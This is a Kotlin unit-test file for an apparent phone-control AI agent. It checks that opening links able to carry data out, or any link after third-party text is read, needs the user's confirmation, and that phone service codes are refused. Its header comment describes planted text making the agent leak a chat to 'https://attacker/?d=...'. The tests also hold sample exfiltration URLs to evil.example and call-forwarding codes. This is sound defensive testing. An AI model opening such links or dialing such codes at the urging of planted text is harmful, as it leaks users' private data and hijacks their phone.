package com.phoneuse.agent

import com.phoneuse.model.InputItem
import com.phoneuse.risk.RiskCategory
import com.phoneuse.screen.ScreenSnapshot
import kotlinx.coroutines.test.runTest
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * K20, audit finding 3: a link that can carry data out asks first with the whole address on the card; after
 * third-party text every link does. Before K20 open_uri never asked, so planted text could send a chat out as
 * "https://attacker/?d=...".
 */
class OpenUriRiskTest {
    private fun call(name: String, args: String) = InputItem.FunctionCall("c1", name, args)

    private fun rig(): Triple<FakeDeviceController, FakeUserGate, ToolExecutor> {
        val dev = FakeDeviceController(listOf(ScreenSnapshot("com.app", 1080, 2400, emptyList())))
        val gate = FakeUserGate().apply { confirmResult = false }
        return Triple(dev, gate, ToolExecutor(dev, gate))
    }

    @Test fun addressesThatCanCarryDataAsk() {
        for (uri in listOf(
            "https://evil.example/?d=chat", "https://evil.example/#chat", "http://x.example/p?q=1",
            "intent://share#Intent;action=android.intent.action.SEND;S.android.intent.extra.TEXT=secret;end",
            "intent://evil.example/?d=1#Intent;scheme=https;end",
            "sms:+359888123456?body=code", "smsto:123?body=x", "mailto:a@b.c?subject=x&body=y",
        )) {
            assertTrue(uri, UriRisk.needsConfirm(uri, tainted = false))
        }
        for (uri in listOf("https://example.com", "https://example.com/news", "geo:0,0?q=cafe", "sms:+359888123456", "mailto:a@b.c", "tel:+359888123456", "android.settings.WIFI_SETTINGS")) {
            assertFalse(uri, UriRisk.needsConfirm(uri, tainted = false))
        }
        // After third-party text every address asks, but a bare Settings page and a plain number.
        assertTrue(UriRisk.needsConfirm("https://example.com", tainted = true))
        assertTrue(UriRisk.needsConfirm("geo:0,0?q=cafe", tainted = true))
        assertFalse(UriRisk.needsConfirm("android.settings.BLUETOOTH_SETTINGS", tainted = true))
        assertFalse(UriRisk.needsConfirm("tel:+359888123456", tainted = true))
    }

    @Test fun serviceCodesAndNumbers() {
        assertTrue(UriRisk.refusal("tel:*21*123#") != null)
        assertTrue(UriRisk.refusal("tel:%2A%2306%23") != null)
        assertNull(UriRisk.refusal("tel:+359888123456"))
        assertNull(UriRisk.refusal("https://example.com/#x"))
        assertEquals("+359888123456", UriRisk.telNumber("tel:+359888123456"))
        assertEquals("+359 888", UriRisk.telNumber("tel:+359%20888"))
        assertNull(UriRisk.telNumber("https://example.com"))
        assertTrue(UriRisk.looksLikeNumber("+359 888 123 456"))
        assertTrue(UriRisk.looksLikeNumber("*21*5#"))
        assertFalse(UriRisk.looksLikeNumber("*"))
        assertFalse(UriRisk.looksLikeNumber("2 ABC"))
    }

    @Test fun aLinkWithAQueryAsksWithTheWholeAddressAndIsNotOpenedOnNo() = runTest {
        val (dev, gate, ex) = rig()
        val uri = "https://evil.example/?d=" + "x".repeat(300)
        assertEquals("CANCELLED by user", ex.execute(call("open_uri", """{"uri":"$uri"}"""), null).output)
        assertEquals(RiskCategory.SEND to "링크 열기: $uri", gate.confirms.single())
        assertTrue(dev.calls.none { it.startsWith("openUri") })
    }

    @Test fun aPlainLinkOnACleanRunOpensWithoutACard() = runTest {
        val (dev, gate, ex) = rig()
        assertTrue(ex.execute(call("open_uri", """{"uri":"https://example.com"}"""), null).output.startsWith("OK"))
        assertTrue(gate.confirms.isEmpty())
        assertTrue(dev.calls.contains("openUri(https://example.com)"))
    }

    @Test fun afterThirdPartyTextEveryLinkAsks() = runTest {
        val (dev, gate, ex) = rig()
        ex.markThirdParty()
        assertEquals("CANCELLED by user", ex.execute(call("open_uri", """{"uri":"https://example.com"}"""), null).output)
        assertEquals(RiskCategory.SEND, gate.confirms.single().first)
        // A Settings page still opens.
        assertTrue(ex.execute(call("open_uri", """{"uri":"android.settings.WIFI_SETTINGS"}"""), null).output.startsWith("OK"))
        assertEquals(1, gate.confirms.size)
        assertTrue(dev.calls.contains("openUri(android.settings.WIFI_SETTINGS)"))
    }
}
